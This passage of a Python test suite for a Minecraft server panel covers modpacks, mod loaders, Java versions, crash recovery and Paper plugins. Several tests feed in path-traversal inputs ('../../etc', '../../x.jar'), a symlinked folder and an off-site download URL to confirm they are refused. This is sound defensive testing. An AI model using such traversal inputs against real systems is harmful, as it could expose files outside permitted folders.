        self.assertEqual((self.in_config(), self.file("server.properties"), self.here()[0]["yours"]), (theirs, properties, ["Lithium"]))
        # Off brings yours back, and what was changed in either stays with it.
        self.file("config/lithium.properties", "a=calm, and more")
        self.flip("off")
        self.assertEqual(self.apply_now()["step"], "done")
        self.assertEqual((self.in_config(), os.path.exists(f"{self.base}/server/config/maps")), (mine, False))
        self.file("config/lithium.properties", "a=mine too")
        self.flip("on")
        self.assertEqual(self.apply_now()["step"], "done")
        self.assertEqual(self.in_config(), {**theirs, "lithium.properties": "a=calm, and more"})
        # A new version only changes what its maker changed.
        self.calm = "2"
        self.calm_brings = {**self.calm_brings, "overrides/config/maps/deep/a.json": "[2]", "overrides/config/needed.toml": "b = 1"}
        self.bring()
        self.assertEqual(self.apply_now()["step"], "done")
        self.assertEqual(self.in_config(), {"lithium.properties": "a=calm, and more", "maps/deep/a.json": "[2]", "needed.toml": "b = 1", "spark.json": "{}"})
        self.calm_brings = {"overrides/config/lithium.properties": "a=calm"}
        # Removing it brings yours back too.
        self.flip("remove")
        self.assertEqual(self.apply_now()["step"], "done")
        self.assertEqual((self.in_config(), self.here()), ({**mine, "lithium.properties": "a=mine too"}, (None, [])))
        self.assertEqual(os.listdir(f"{self.base}/server/mods/.classypanel-packs"), ["state.json"])

    def test_a_modpack_without_what_nothing_needs(self):
        self.calm = "1"
        self.calm_more = {"libidle": self.mod("libidle", "1"), "libused": self.mod("libused", "1", depends={"libdeep": "*"}), "libdeep": self.mod("libdeep", "1"),
                          "user": self.mod("user", "1", depends={"libused": "*"}), "screen": self.mod("screen", "1", environment="client")}
        offer = {mod["name"]: (mod["go"], mod["spare"]) for mod in self.updates("modpack", id="calm")[1]["mods"]}
        self.assertEqual((offer["Libidle"], offer["User"], offer["Lithium"]), (("", True), ("add", False), ("", False)))
        self.assertEqual(self.bring()["step"], "ready")
        # The mods themselves say what they need, also if Modrinth doesn't. What's marked for players in its own file goes too.
        pack, waits = self.here()
        self.assertEqual([file for _, file in waits], ["libdeep-1.jar", "libused-1.jar", "maps-1.jar", "needed-1.jar", "user-1.jar"])
        self.assertEqual((pack["mods"], pack["brought"], self.extras()["problems"], self.extras()["trash"]), (6, 5, [], []))
        self.flip("cancel")
        # One that a mod of your own needs comes along.
        self.send("mods", "mine.jar", self.mod("mine", "1", depends={"libidle": "*"}))
        self.bring()
        self.assertIn(("add", "libidle-1.jar"), self.here()[1])
        self.assertEqual(self.extras()["problems"], [])

    def test_a_modpack_without_those_keeps_its_name(self):
        self.calm, self.calm_more = "1", {"libidle": self.mod("libidle", "1"), "zoom": self.mod("zoom", "1")}
        self.make_pack(mods=("libidle", "zoom"), needs={"minecraft": "26.4", "fabric-loader": "0.20.1"})
        self.calm_pack = lambda: self.mrpack
        job = self.play("calm")
        self.assertEqual(job["step"], "ready", job)
        after = self.extras()["next"]
        self.assertEqual((after["pack"]["name"], after["pack"]["version"]), ("Calm", "1.2"))
        self.assertEqual(self.apply_now()["step"], "done")
        self.assertEqual(self.mods(), ["zoom.jar"])

    def test_more_mods_than_fit_in_a_small_pack(self):
        """Big modpacks have hundreds of mods, and those can look for updates too."""
        found = updates.check
        many = [{"hash": f"{i:0128x}", "kind": "mods"} for i in range(450)]
        said = {"version_files": {}, "version_files/update": {}}
        with unittest.mock.patch.object(updates, "api", lambda path, body=None: said[path]):
            self.assertEqual({one["state"] for one in found(many, "26.4").values()}, {"unknown"})

    def test_the_libraries_that_nothing_names(self):
        import updates
        kinds = {"lib": ["library"], "deep": ["library"], "idle": ["library"], "must": ["library"], "both": ["library", "utility"], "game": ["utility"], updates.FABRIC_API_ID: ["library"]}
        about = {name: {"categories": kind, "client_side": "required" if name == "must" else "optional", "server_side": "required" if name == "must" else "optional"} for name, kind in kinds.items()}
        needs = {"game": "lib", "lib": "deep"}
        files = {name: {"dependencies": [{"project_id": needs[name], "dependency_type": "required"}] if name in needs else []} for name in kinds}
        self.assertEqual(updates.spare(files, about, []), {"idle"})
        self.assertEqual(updates.spare(files, about, [{"dependencies": [{"project_id": "idle", "dependency_type": "optional"}]}]), set())

    def test_only_the_settings_of_a_modpack(self):
        """All of its mods are here already, so nothing but its settings waits."""
        self.calm, self.calm_brings = "1", {"overrides/config/lithium.properties": "a=calm"}
        self.file("config/lithium.properties", "a=mine")
        for name in ("needed", "maps"):
            self.send("mods", f"{name}-1.jar", self.mod(name, "1"))
        self.assertEqual(self.apply_now()["step"], "done")
        self.bring()
        waits = [("change", "the settings of a modpack")]
        self.assertEqual((self.here()[1], self.here()[0]["fresh"]), (waits, True))
        self.do("clear")
        self.assertEqual(self.here(), (None, []))
        self.bring()
        self.assertEqual(self.apply_now()["step"], "done")
        self.assertEqual((self.in_config()["lithium.properties"], self.here()[1]), ("a=calm", []))
        self.assertEqual(self.flip("remove")[1], waits)
        self.assertEqual(self.flip("cancel")[1], [])
        self.flip("remove")
        self.assertEqual(self.apply_now()["step"], "done")
        self.assertEqual((self.in_config()["lithium.properties"], self.here()), ("a=mine", (None, [])))
        self.assertIn("needed-1.jar", self.mods())
        # Without settings there's nothing to wait for.
        self.calm_brings = {}
        self.bring()
        self.assertEqual((self.here()[1], self.here()[0]["fresh"]), ([], False))
        self.assertEqual(self.flip("remove"), (None, []))

    def test_settings_of_two_modpacks_and_a_power_cut(self):
        import files
        folder = tempfile.mkdtemp(dir=self.base)
        with unittest.mock.patch.multiple(files, SERVER=folder, STORE=folder + "/store"):
            def put(path, text):
                os.makedirs(os.path.dirname(f"{folder}/{path}"), exist_ok=True)
                with open(f"{folder}/{path}", "w") as f:
                    f.write(text)

            def live():
                with open(f"{folder}/config/a.json") as f:
                    return f.read()
            on = {"one", "two"}
            packs = {name: {**dict.fromkeys(files.IN_PACK, "x"), "mods": [name], "brought": [name], "settings": {"config/a.json": "x"}} for name in ("one", "two")}
            put("config/a.json", "mine")
            put("mods/" + files.JOINED, "{}")
            for name in packs:
                put(f"mods/{files.ASIDE}/{name}/config/a.json", name)
            with unittest.mock.patch.multiple(files, joined=lambda: packs, pack_rows=lambda _: [{"id": name, "will": name in on} for name in packs]):
                files.settle_settings()
                self.assertEqual(live(), "two")
                on.remove("one")
                files.settle_settings()
                self.assertEqual(live(), "two")
                on.add("one")
                files.settle_settings()
                self.assertEqual(live(), "one")  # what was switched on last wins
                on.remove("one")
                files.settle_settings()
                self.assertEqual(live(), "two")
                on.clear()
                real, tries = files.put_file, []

                def cut(source, target):  # the power goes out halfway
                    tries.append(target)
                    if len(tries) == 2:
                        with open(target, "w") as f:
                            f.write("half")
                        raise OSError("no power")
                    real(source, target)
                with unittest.mock.patch.object(files, "put_file", cut), self.assertRaises(OSError):
                    files.settle_settings()
                files.settle_settings()
                self.assertEqual(live(), "mine")
                on.add("two")
                files.settle_settings()
                self.assertEqual(live(), "two")
                # Never through a link.
                on.clear()
                shutil.rmtree(folder + "/config")
                os.symlink(self.base, folder + "/config")
                files.settle_settings()
                self.assertFalse(os.path.exists(self.base + "/a.json"))

    def test_a_modpack_in_the_world_you_have_or_nothing(self):
        own = self.tree()
        self.calm, self.maps_served = "1", b"something else"
        self.assertEqual(self.bring()["step"], "failed")
        self.assertEqual((self.here(), self.tree()), ((None, []), own))
        self.maps_served = None
        self.make_pack()
        self.calm = None
        job = self.bring("skies")
        self.assertIn("isn't out for fabric on minecraft 26.4", job["error"])
        # Turned off counts as here, and adding the pack turns it on.
        self.calm = "1"
        self.do("off", kind="mods", file="lithium-1.jar")
        self.assertEqual(self.apply_now()["step"], "done")
        self.assertEqual({mod["name"]: mod["go"] for mod in self.updates("modpack", id="calm")[1]["mods"]}["Lithium"], "on")
        self.bring()
        self.assertIn(("on", "lithium-1.jar"), self.here()[1])

    def test_a_modpack_that_does_not_work_changes_nothing(self):
        own = self.tree()
        self.make_pack(mods=("bad",))
        self.assertEqual(self.play()["step"], "ready")
        job = self.apply_now()
        self.assertEqual((job["step"], "Mod Bad needs Good" in job["error"]), ("failed", True), job)
        self.assertEqual((self.tree(), self.level()), (own, "myworld"))
        self.do("clear")
        for wrong, said in (({"needs": {"minecraft": "26.3", "quilt-loader": "1"}}, "made for quilt"), ({"needs": {"minecraft": "1.20.1", "forge": "47.4.0"}}, "this needs forge 47.4.0 for minecraft 1.20.1"),
                            ({"extra": [{"path": "../../x.jar", "hashes": {"sha512": "0" * 128}, "downloads": [self.web + "/cdn/skies/x"], "fileSize": 1}]}, "damaged"),
                            ({"extra": [{"path": "mods/x.jar", "hashes": {"sha512": "0" * 128}, "downloads": [self.web + "/cdn/skies/x.jar"], "fileSize": 4}]}, "fingerprint"),
                            ({"extra": [{"path": "mods/x.jar", "hashes": {"sha512": "0" * 128}, "downloads": ["https://elsewhere.example/x.jar"], "fileSize": 4}]}, "isn't allowed"),
                            ({"overrides/logs/x": "x", "overrides/myworld/x": "x"}, "folder called myworld")):
            self.make_pack(**wrong)
            job = self.play()
            self.assertEqual((job["step"], said in job["error"]), ("failed", True), job)
            after = self.extras()
            self.assertEqual((after["next"], after["pending"], os.path.exists(f"{self.base}/panel-files/pending/pack")), (None, [], False))
        self.assertEqual(self.tree(), own)

    def test_a_modpack_with_an_older_java(self):
        self.make_pack()
        self.java = 21
        job = self.play()
        self.assertEqual((job["step"], "java 21 didn't install" in job["error"]), ("failed", True), job)
        self.assertTrue(self.ran("start classypanel-java@21.service"))
        shutil.copytree(f"{self.base}/jdk", f"{self.base}/jvms/java-21-openjdk-amd64")
        self.assertEqual(self.play()["step"], "ready")
        self.assertEqual(self.apply_now()["step"], "done")
        self.assertIn("jvms/java-21-openjdk-amd64/bin/java", self.command().stdout)
        self.do("world", do="use", name="myworld")
        self.assertEqual(self.apply_now()["step"], "done")
        self.assertNotIn("jvms", self.command().stdout)

    def give_forge(self, version, name="forge (1).jar", data=None):
        data = data or forge_installer(version)
        return self.send("forge", name, data)

    def fresh(self, **more):
        status, reply = self.updates("fresh", **{"name": "Old times", "seed": "", **more})
        self.assertEqual(status, 200, reply)
        return self.until_ready()

    def until_ready(self):
        for _ in range(100):
            job = self.ask("/api/state")[1]["job"]
            if job["step"] in ("ready", "failed"):
                return job
            time.sleep(0.1)
        self.fail(job)

    def test_a_new_world_on_another_version(self):
        self.assertEqual(self.updates("releases")[1]["releases"], ["26.4.1", "26.4", "26.3", "1.20.1", "1.16.5"])
        own = self.tree()
        self.java = 8
        self.vanilla = zipped(**{"net/minecraft/server/MinecraftServer.class": "x"})  # how mojang's file looked before 1.14
        job = self.fresh(version="1.16.5", mode="modded")
        self.assertEqual((job["step"], "java 8 didn't install" in job["error"]), ("failed", True), job)
        self.assertEqual((self.extras()["next"], self.extras()["pending"], self.tree()), (None, [], own))
        shutil.copytree(f"{self.base}/jdk", f"{self.base}/jvms/java-8-openjdk-amd64")
        self.assertEqual(self.fresh(version="1.16.5", mode="modded", name="../x")["step"], "failed")
        self.assertEqual(self.fresh(version="1.16.5", mode="modded", type="minecraft:large_biomes", hardcore=True)["step"], "ready")
        self.assertEqual(self.tree(), own)
        self.assertEqual(self.updates("fresh", name="Another", version="26.3", mode="datapacks")[0], 409)  # and what waits stays
        self.assertEqual(self.extras()["next"]["version"], "1.16.5")
        self.assertEqual(self.apply_now()["step"], "done")
        self.assertEqual((self.level(), self.mods()), ("Old times", []))
        self.assertIn("\nlevel-type=largeBiomes\nhardcore=true", self.file("server.properties"))  # what it was called back then
        self.assertIn("mc.1.16.5-", self.command().stdout)
        self.assertIn("java-8-openjdk", self.command().stdout)
        # Mods can be added there, and its version can go up, with its own java
        self.assertEqual(self.send("mods", "old.jar", self.mod("old", "1", depends={"minecraft": "1.16.5"}))[0], 200)
        self.assertEqual(self.extras()["problems"], [])
        self.assertEqual(self.apply_now()["step"], "done")
        self.assertEqual(self.mods(), ["old.jar"])
        self.java = 17
        shutil.copytree(f"{self.base}/jdk", f"{self.base}/jvms/java-17-openjdk-amd64")
        self.assertEqual(self.prepare(version="1.20.1")["step"], "ready")
        self.assertEqual((self.extras()["next"]["java"], self.extras()["next"]["pack"]["name"]), (17, ""))
        self.do("clear")
        self.file("Old times/level.dat", "x")
        self.assertEqual(self.do("world", do="use", name="myworld")[0], 200)
        self.assertEqual(self.apply_now()["step"], "done")
        self.assertEqual((self.level(), "jvms" in self.command().stdout), ("myworld", False))
        self.assertIn("spark.jar", self.mods())
        self.assertEqual(self.do("world", do="use", name="Old times")[0], 200)
        self.assertEqual(self.apply_now()["step"], "done")
        self.assertEqual((self.level(), self.mods()), ("Old times", ["old.jar"]))

    def test_forge_with_an_installer_of_your_own(self):
        shutil.copytree(f"{self.base}/jdk", f"{self.base}/jvms/java-17-openjdk-amd64")
        self.java = 17
        job = self.fresh(version="1.20.1", mode="forge")
        self.assertEqual((job["step"], job["forge"]), ("failed", {"game": "1.20.1", "loader": None}), job)
        self.assertIn("isn't forge's installer", self.give_forge("", data=self.mod("lithium", "1"))[1]["error"])
        status, reply = self.give_forge("1.20.1-47.4.32", data=forge_installer("1.20.1-47.4.32") + b" ")  # somebody changed it
        self.assertEqual((status, "isn't the one forge made" in reply["error"]), (422, True), reply)
        self.assertEqual(os.listdir(f"{self.base}/panel-files/forge"), [])
        self.assertEqual(self.give_forge("1.20.1-47.4.32"), (200, {"file": "forge-1.20.1-47.4.32-installer.jar", "game": "1.20.1", "loader": "47.4.32"}))
        # what waited for it goes on by itself, once
        self.assertEqual(self.updates("again")[0], 200)
        self.assertEqual(self.until_ready()["step"], "ready")
        self.assertEqual(self.updates("again")[0], 409)
        self.assertEqual(self.apply_now()["step"], "done")
        self.assertIn("java-17-openjdk-amd64/bin/java -Xmx", self.command().stdout)
        self.assertIn(" @libraries/net/minecraftforge/forge/1.20.1-47.4.32/unix_args.txt nogui", self.command().stdout)
        self.assertEqual(self.send("mods", "gears.jar", forge_mod("gears", "1", [("forge", "[47,)"), ("minecraft", "[1.20.1,1.21)")]))[0], 200)
        self.assertEqual(self.extras()["problems"], [])
        self.assertIn("made for fabric, and this server runs forge", self.send("mods", "other.jar", self.mod("other", "1"))[1]["error"])
        self.assertIn("made for neoforge", self.send("mods", "neo.jar", neoforge_mod("neo", "1"))[1]["error"])
        self.assertEqual(self.send("mods", "new.jar", forge_mod("new", "1", [("forge", "[50,)")]))[0], 200)
        self.assertEqual([(p["kind"], p["id"]) for p in self.extras()["problems"]], [("version", "forge")])

    def test_old_forge(self):
        shutil.copytree(f"{self.base}/jdk", f"{self.base}/jvms/java-8-openjdk-amd64")
        self.java = 8
        self.assertEqual(self.give_forge("1.16.5-36.2.42")[0], 200)
        self.assertEqual(self.fresh(version="1.16.5", mode="forge")["step"], "ready")
        self.assertEqual(self.apply_now()["step"], "done")
        said = self.command().stdout
        self.assertIn("-jar forge-1.16.5-36.2.42.jar nogui", said)
        self.assertIn("-Dlog4j2.formatMsgNoLookups=true", said)
        old = zipped(**{"mcmod.info": '[{"modid": "gears", "name": "Gears", "version": "${version}"}]', "a/Gears.class": b"\xca\xfe\xba\xbe\0\0\0\x34"})
        self.assertEqual({k: compat.scan(io.BytesIO(old), "forge")[k] for k in ("id", "name", "version", "java")}, {"id": "gears", "name": "Gears", "version": "", "java": 8})
        bare = zipped(**{"a/Gears.class": b"\xca\xfe\xba\xbe\0\0\0\x34 Lnet/minecraftforge/fml/common/Mod;"})
        self.assertEqual(compat.scan(io.BytesIO(bare), "forge")["name"], "Gears")
        self.assertEqual(compat.scan(io.BytesIO(zipped(a="b")), "forge"), {})
        for name, wanted in (("forge-1.7.10-10.13" + ".4.1614-1.7.10-installer.jar", ("1.7.10", "10.13" + ".4.1614")), ("forge-26.4.1-68.0.2-installer.jar", ("26.4.1", "68.0.2")), ("forge-1.20.1-47.4.32.jar", None)):
            match = start.FORGE.fullmatch(name)
            self.assertEqual(match and match.groups(), wanted, name)

    def test_a_modpack_for_forge(self):
        shutil.copytree(f"{self.base}/jdk", f"{self.base}/jvms/java-17-openjdk-amd64")
        self.java = 17
        self.make_pack(needs={"minecraft": "1.20.1", "forge": "47.4.0"})
        self.assertEqual(self.play()["forge"], {"game": "1.20.1", "loader": "47.4.0"})
        self.give_forge("1.20.1-47.4.32")
        self.assertEqual(self.play()["step"], "failed")  # that very version
        self.give_forge("1.20.1-47.4.0")
        self.assertEqual(self.play()["step"], "ready")
        self.assertEqual(self.apply_now()["step"], "done")
        self.assertIn("forge/1.20.1-47.4.0/unix_args.txt", self.command().stdout)

    def test_a_mod_that_needs_a_newer_java(self):
        self.assertEqual(self.updates("java", java=26)[0], 400)
        shutil.copytree(f"{self.base}/jdk", f"{self.base}/jvms/java-25-openjdk-amd64")
        with open(f"{self.base}/jdk/release", "w") as f:
            f.write('JAVA_VERSION="21.0.1"')
        self.java = 21
        self.assertEqual(self.updates("java", java=25)[0], 200)
        self.assertEqual(self.until_ready()["step"], "ready")
        self.assertEqual(self.extras()["next"]["java"], 25)
        self.assertEqual(self.apply_now()["step"], "done")
        self.assertIn("java-25-openjdk", self.command().stdout)
        self.assertEqual(self.prepare(mode="datapacks")["step"], "ready")  # and it stays
        self.assertEqual(self.extras()["next"]["java"], 25)

    def test_the_power_goes_out_while_worlds_change(self):
        """Wherever it stops, the next start has the old world with its own mods, or the new one with all of its own."""
        self.make_pack()
        self.assertEqual(self.play()["step"], "ready")
        own, whole = self.tree(), 0
        shutil.copytree(self.base, f"{self.dir}/before", symlinks=True)
        script = f"""
import os, sys
sys.path.insert(0, {ROOT + '/app'!r})
import files, modpacks
left = [int(sys.argv[1])]
def counted(work):
    def step(*args, **more):
        left[0] -= 1
        if left[0] < 0:
            os._exit(9)
        return work(*args, **more)
    return step
for name in ("rename", "replace", "remove"):
    setattr(os, name, counted(getattr(os, name)))
files.apply()
"""
        for steps in range(60):
            shutil.rmtree(self.base)
            shutil.copytree(f"{self.dir}/before", self.base, symlinks=True)
            self.arm()
            done = subprocess.run([sys.executable, "-c", script, str(steps)], env=self.helper_env, capture_output=True, text=True)
            self.start()
            now = {k: v for k, v in self.tree().items() if not k.startswith(".classypanel-sets")}
            if self.level() == "myworld":
                self.assertEqual(now, own, steps)
                self.assertIn(LAUNCHER, self.command().stdout)
            else:
                whole += 1
                self.assertEqual((self.level(), self.mods(), "skydata/a.txt" in now, "config/a.json" in now), ("Skies", ["birds.jar", "clouds.jar"], True, False), steps)
                self.assertIn("mc.26.3-", self.command().stdout)
                self.assertTrue(os.path.isfile(f"{self.base}/server/.classypanel-sets/own/mods/spark.jar"))
            self.assertFalse(os.path.exists(f"{self.base}/server/.classypanel-sets/moving.json"), steps)
            if not done.returncode:
                break
        self.assertEqual((done.returncode, whole > 0), (0, True), done.stderr)

    def test_neoforges_download_is_checked(self):
        self.neo_print = "0" * 64
        self.assertIn("didn't match its fingerprint", self.prepare(mode="neoforge")["error"])
        self.assertIsNone(self.extras()["next"])

    def test_what_neoforge_mods_need(self):
        self.assertEqual([compat.maven_range(r) for r in ("[1.2,2)", "[1,)", "(,3]", "[1.0]", "2.1", "", "[1,2),[3,)")],
                         [[">=1.2 <2"], [">=1"], ["<=3"], ["=1.0"], [">=2.1"], ["*"], [">=1 <2", ">=3"]])
        inner = neoforge_mod("base", "1.5")
        mod = compat.scan(io.BytesIO(neoforge_mod("big", "${file.jarVersion}", [("base", "required", "[1,)", "BOTH"), ("extra", "required", "[2,)", "BOTH"), ("bad", "incompatible", "[1,)", "BOTH"),
                                                                              ("maybe", "optional", "[1,)", "BOTH"), ("neoforge", "required", "[27,)", "BOTH")],
                                                   **{"META-INF/MANIFEST.MF": "Implementation-Version: 3.1\n", "META-INF/jarjar/metadata.json": json.dumps({"jars": [{"path": "base.jar"}]}), "base.jar": inner})), "neoforge")
        self.assertEqual((mod["version"], [m["id"] for m in mod["inside"]]), ("3.1", ["base"]))
        found = compat.problems([("big.jar", mod), ("bad.jar", compat.scan(io.BytesIO(neoforge_mod("bad", "1")), "neoforge"))], "26.4", "26.4.0.12-beta", 25, "neoforge")
        self.assertEqual([(p["kind"], p["id"]) for p in found], [("missing", "extra"), ("version", "neoforge"), ("breaks", "bad")])
        self.assertEqual(compat.scan(io.BytesIO(inner)), {})  # fabric doesn't know it
        for version, game in (("26.4.1.7-beta", "26.4.1"), ("26.4.0.3", "26.4"), ("21.1.5", "1.21.1"), ("21.0.9", "1.21"), ("20.4.237", "1.20.4")):
            self.assertEqual(start.neoforge_game(version), game)

    def test_neoforges_log_reads_like_minecrafts(self):
        said = ["[13:15:53] [main/ERROR] [ne.ne.fm.lo.ModSorter/LOADING]: Missing or unsupported mandatory dependencies:", "\tMod ID: 'terrablender'",
                "[13:15:53] [main/ERROR] [ne.ne.fm.lo.FMLLoader/]: Mod biomesoplenty requires terrablender 26.3.0.0.6 or above"]
        self.assertEqual(trial.why(said), ("neoforge says some mods don't fit together", ["Mod biomesoplenty requires terrablender 26.3.0.0.6 or above"]))
        line = "[13:05:39] [Server thread/INFO] [minecraft/MinecraftServer]: Some_1 joined the game"
        self.assertEqual(panel.MC_LINE.match(line).groups(), ("INFO", "Some_1 joined the game"))
        self.assertRegex("[13:05:39] [Server thread/INFO] [minecraft/MinecraftServer]: <Some_1> hi", panel.CHAT_SEARCH)
        self.assertEqual(panel.MC_LINE.match("[13:05:39] [Server thread/INFO]: [a/b]: hi")[2], "[a/b]: hi")

    def test_upgrade_without_fabric_then_mods_later(self):
        self.fabric = False
        self.assertIn("fabric doesn't support", self.prepare(version="26.4.1")["error"])
        self.assertIsNone(self.extras()["next"])
        self.assertEqual(self.prepare(version="26.4.1", mode="datapacks")["step"], "ready")
        self.assertEqual(self.apply_now()["step"], "done")
        self.assertIn(".fabric/server/26.4.1-server.jar nogui", self.command().stdout)
        self.fabric = True
        self.assertEqual(self.prepare(mode="modded")["step"], "ready")
        self.assertEqual(self.apply_now()["step"], "done")
        self.assertIn("fabric-server-mc.26.4.1-", self.command().stdout)

    def test_a_backup_on_its_own_shows_up(self):
        self.put("backup", "activating")
        for seconds, usual in (((104,), None), ((100, 104), 102), ((900, 100, 104, 500, 102, 103), 103)):  # one says too little, and a single odd one doesn't count
            self.put("lastbackup", "\n".join(f"OK: server-2026-12-18-12-00.tar.gz (3.2G, {s}s)" for s in seconds))
            job = self.ask("/api/state")[1]["job"]
            self.assertEqual((job["step"], job["steps"][0]["state"], job["steps"][0]["expect"]), ("backup", "now", usual))
        self.put("backup", "inactive")
        self.assertIsNone(self.ask("/api/state")[1]["job"])

    def test_the_test_units_let_tar_work(self):
        for name in ("minecraft-test", "minecraft-test-files"):
            with open(f"{ROOT}/deploy/{name}.service") as f:
                self.assertNotIn("\nRestrictSUIDSGID=", f.read())

    def test_java_too_old(self):
        self.java = 29
        self.assertIn("java 29 didn't install", self.prepare(version="26.4.1")["error"])
        self.assertIsNone(self.extras()["next"])

    def test_someone_who_came_and_went_gets_into_the_backup(self):
        self.prepare(version="26.4.1")
        self.put("joined", "[12:00:00] [Server thread/INFO]: classy117 joined the game")
        self.assertEqual(self.apply_now()["step"], "done")
        with open(os.path.join(self.dir, "calls")) as f:
            self.assertEqual(f.read().count("start minecraft-backup.service"), 2)

    def test_players_hold_it_back(self):
        self.prepare(version="26.4.1")
        self.game.online = 1
        status, reply = self.ask("/api/minecraft/apply", {"players": 1})
        self.assertEqual((status, "until nobody is" in reply["error"]), (409, True))

    def test_the_page_cannot_reach_inside_steps(self):
        for body in ({"op": "setup", "version": "26.4.1", "mode": "plain"}, {"op": "arm"}, {"op": "have", "file": LAUNCHER}):
            self.assertIn(self.ask("/api/minecraft/files", body)[0], (400, 404))
        self.assertEqual(self.send("server", "26.4.1-server.jar", self.vanilla)[0], 404)
        self.assertEqual(self.updates("prepare", version="../../etc")[0], 200)
        self.assertEqual(self.finish()["step"], "failed")

    def test_a_damaged_choice_never_starts_another_version(self):
        self.file(".classypanel.json", "{")
        self.assertNotEqual(self.command().returncode, 0)
        self.file(".classypanel.json", json.dumps({"version": "26.5", "loader": "1", "launcher": None, "mode": "plain"}))
        self.assertIn("is missing", self.command().stderr)


# These reuse the setup of the class they build on, not its tests.
for _child, _parent in ((UpgradeTest, UpdatesTest), (UpdatesTest, FilesTest), (FilesTest, PanelTest)):
    for _name in [n for n in dir(_parent) if n.startswith("test_") and n not in vars(_child)]:
        setattr(_child, _name, None)
del _child, _parent  # or unittest would run them a second time


class PaperTest(UpgradeTest):
    """A Paper server: plugins, Paper's own builds, and no switching to Fabric."""

    def setUp(self):
        super().setUp()
        shutil.rmtree(f"{self.base}/server/mods")
        os.remove(f"{self.base}/server/{LAUNCHER}")
        os.makedirs(f"{self.base}/server/plugins/Essentials")
        self.file("paper-26.4-11.jar", paperclip("26.4"))
        self.file("plugins/essentials.jar", plugin("Essentials", "2.21"))
        self.file("plugins/Essentials/config.yml", "x: 1\n")
        self.file(".classypanel.json", json.dumps({"version": "26.4", "loader": None, "launcher": "paper-26.4-11.jar", "mode": "paper"}))
        self.make_backup("2026-01-02-00-00")

    def plugins(self):
        return sorted(os.listdir(f"{self.base}/server/plugins"))

    def test_plugins_are_listed_and_only_plugins_go_in(self):
        found = self.extras()
        self.assertEqual(found["setup"]["mode"], "paper")
        self.assertEqual(found["mods"], [])
        item = found["plugins"][0]
        self.assertEqual((item["file"], item["on"], item["info"]["name"], item["info"]["version"], item["info"]["game"]), ("essentials.jar", True, "Essentials", "2.21", "1.21+"))
        status, reply = self.send("mods", "lithium-2.jar", self.mod("lithium", "2"))
        self.assertEqual(status, 422)
        self.assertIn("this server runs paper", reply["error"])
        status, reply = self.send("plugins", "lithium-2.jar", self.mod("lithium", "2"))
        self.assertEqual((status, reply["error"]), (422, "that's a mod. this server runs paper, which uses plugins."))
        self.assertEqual(self.send("plugins", "worldedit.jar", zipped(plugin__yml="name: WorldEdit\n"))[0], 422)  # no main: not a plugin
        status, reply = self.send("plugins", "essentials-2.22.jar", plugin("Essentials", "2.22"))
        self.assertEqual(status, 200, reply)
        self.assertEqual([(c["do"], c["file"]) for c in reply["pending"]], [("remove", "essentials.jar"), ("add", "essentials-2.22.jar")])
        self.assertEqual(self.apply_now()["step"], "done")
        self.assertEqual(self.plugins(), ["Essentials", "essentials-2.22.jar"])  # its settings stay

    def test_a_fabric_server_takes_no_plugins(self):
        self.file(".classypanel.json", json.dumps({"version": "26.4", "loader": "0.20.1", "launcher": LAUNCHER, "mode": "modded"}))
        self.file(LAUNCHER, "launcher")
        status, reply = self.send("plugins", "essentials.jar", plugin("Essentials"))
        self.assertEqual((status, reply["error"]), (422, "plugins only run on a paper server. this one runs fabric, which uses mods."))
        status, reply = self.send("mods", "essentials.jar", plugin("Essentials"))
        self.assertEqual((status, reply["error"]), (422, "that's a paper plugin. this server runs fabric, which uses mods."))

    def test_a_newer_paper_build(self):
        self.paper_unstable.add("26.4.1")
        self.assertIn("-jar paper-26.4-11.jar nogui", self.command().stdout)
        self.updates("check")
        found = self.extras()
        self.assertEqual((found["upgrade"], found["build"]), (None, 12))  # 26.4.1 and 26.5 have no stable build, and 13 is a beta
        self.paper_served = b"not paper"
        self.assertEqual(self.prepare()["step"], "failed")  # its fingerprint doesn't match
        self.paper_served = None
        self.assertEqual(self.prepare()["step"], "ready")
        found = self.extras()
        self.assertEqual((found["next"]["launcher"], found["next"]["mode"], found["build"]), ("paper-26.4-12.jar", "paper", None))
        job = self.apply_now()
        self.assertEqual(job["step"], "done", job)
        self.assertIn("-Xmx5G -jar paper-26.4-12.jar nogui", self.command().stdout)
        with open(f"{self.base}/jdk/bin/patched") as f:
            self.assertIn("-Dpaperclip.patchonly=true -jar paper-26.4-12.jar", f.read())
        self.assertTrue(os.path.exists(f"{self.base}/server/cache/mojang.jar"))  # what the test start fetched, so the real start doesn't
        self.assertIsNone(self.extras()["build"])

    def test_a_newer_minecraft_on_paper(self):
        self.updates("check")
        found = self.extras()
        self.assertEqual((found["upgrade"], found["build"]), ("26.4.1", None))  # the newest one paper has a stable build for
        self.assertEqual(self.prepare(version="26.4.1")["step"], "ready")
        found = self.extras()
        self.assertEqual((found["next"]["launcher"], found["next"]["unlisted"]), ("paper-26.4.1-12.jar", ["Essentials"]))
        self.assertEqual(self.apply_now()["step"], "done")
        self.assertIn("-jar paper-26.4.1-12.jar nogui", self.command().stdout)
        self.assertEqual(self.prepare(version="26.4")["step"], "failed")  # no going back

    def test_a_paper_server_stays_one(self):
        for mode in ("modded", "datapacks", "plain"):
            job = self.prepare(mode=mode)
            self.assertEqual(job["step"], "failed")
            self.assertIn("a paper server stays a paper server", job["error"])
        self.assertIsNone(self.extras()["next"])

    def test_a_plugin_that_does_not_load_is_named(self):
        self.send("plugins", "broken.jar", plugin("Broken"))
        job = self.apply_now()
        self.assertEqual(job["step"], "failed")
        self.assertIn("broken.jar: it didn't load: Unknown/missing dependency plugins: [Vault]", job["error"])
        test = self.extras()["test"]
        self.assertEqual((test["up"], list(test["plugins"])), (True, ["broken.jar"]))
        self.assertFalse(self.ran("restart minecraft.service"))
        self.assertEqual(self.do("allow")[0], 200)
        self.assertEqual(self.apply_now()["step"], "done")
        self.assertIn("broken.jar", self.plugins())

    def test_papers_log_reads_like_minecrafts(self):
        server = {"id": "minecraft"}
        line = panel.read_line(json.dumps({"MESSAGE": "[12:00:01 INFO]: <classy117> hello", "_SYSTEMD_UNIT": "minecraft.service"}), server)
        self.assertEqual((line["level"], line["chat"]["who"], line["chat"]["text"]), ("INFO", "classy117", "hello"))
        line = panel.read_line(json.dumps({"MESSAGE": "[12:00:01 WARN]: Can't keep up!", "_SYSTEMD_UNIT": "minecraft.service"}), server)
        self.assertEqual(line["level"], "WARN")
        self.assertRegex("[12:00:01 WARN]: Can't keep up! Is the server overloaded?", panel.games.KINDS["minecraft"].lag_line)


for _name in [n for n in dir(UpgradeTest) if n.startswith("test_") and n not in vars(PaperTest)]:
